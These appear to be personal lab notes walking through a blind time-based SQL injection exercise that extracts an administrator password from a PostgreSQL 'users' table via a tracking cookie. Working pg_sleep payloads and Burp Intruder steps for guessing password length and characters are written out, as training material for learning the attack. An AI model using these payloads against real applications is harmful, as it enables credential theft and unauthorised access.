# What we know
- The lab got blind SQL Injection vulnerability
- The app use tracking cookie to `perform SQL query`
- Since the query is executed synchronously, it is possible to trigger conditional time delays to infer information
- Contain a different table named `users` with column named `username` and `password`
- We need to exploit and get the `administrator`password
- Check [[SQL Injection Cheat Sheet]] unconditional time delay

# Checking timebased SQL injection

- Start your burpsuite and intercept the main page traffic by reloading the page
- Send the intercept traffic to Repeater

![[Screenshot 2026-12-17 at 11.22.31 AM.png]]

- We discover the trackingID. Change its value into 

```bash
# x' to close the query early
# We use + as space substitute because of URL encoding
# The query means runs conditional check when 1=1 (True) go to sleep for 10 sec if not True go sleep for 0 sec
# -- then we comment the rest of the query
x'%3BSELECT+CASE+WHEN+(1=1)+THEN+pg_sleep(10)ELSE+pg_sleep(0)+END--;

```

![[Screenshot 2026-12-17 at 11.30.12 AM.png]]

- Click Send. If the request got delay to load. We confirmed our payload is working and confirmed the SQL injection time based.
- Now we check if Administrator is exist inside username column

# Checking username existence 

```bash
x'%3BSELECT+CASE+WHEN+(username='administrator')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```

![[Screenshot 2026-12-28 at 12.08.44 AM.png]]

- Same. If its takes time, the payload working and the username exist in the users table with username column

# Guessing the password Length
- For the password we need to find out the length of the password. Then what letter on each of the sequence number. Then we can get the administrator password.
- We need to do all that by looking the server response timing. 
- If its 10 sec means we get it right else its not
- So first we need to test the payload first

```bash
# We know the password definitely more than 1 so we test with > 1
# If sleep then we know its working
x'%3BSELECT+CASE+WHEN+(username='administrator'+AND+LENGTH(password)>1)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```

- Send the request to intruder after that
- Set the payload position 
- Set Payload type as number
- From 1 to 30 with step 1
- We use sniper attack because its simple

```bash
# Right beside LENGTH(password)=
# Because we want to know the exact length so we use equal
x'%3BSELECT+CASE+WHEN+(username='administrator'+AND+LENGTH(password)=$$)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```

![[Screenshot 2026-12-28 at 12.24.49 AM.png]]

- Start the attack and we realised payload 20 is taking some time
- In fact payload 20 Response received is sooo high compare other. 
- With that we discover that the password length is 20

![[Screenshot 2026-12-28 at 12.27.31 AM.png]]

# Guessing each letter in the password column

- Now we need to look what the first letter in the password is. Then move on into the next one. Until it reached 20 letter. Then we will filter the result and combine all the letter to get the administrator password
- To do that we will use `cluster bomb` attack

```bash
# We use SUBSTRING(column name,letter position,start position)
x'%3BSELECT+CASE+WHEN+(username='administrator'+AND+SUBSTRING(password,$$,1)='$$')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```
- Set the first payload position as a number from 1 to 20 with 1 step 

![[Screenshot 2026-12-28 at 4.22.24 PM.png]]

- Set the 2nd payload position as simple list and insert every letter from A-z. Just copy and then paste them

![[Screenshot 2026-12-28 at 4.23.19 PM.png]]

- Now Start Attack and wait

![[Screenshot 2026-12-28 at 4.55.11 PM.png]]
- Once finished, sort them. Click the response received, then the payload 1. 
- Gather all the letter and login with the credential. 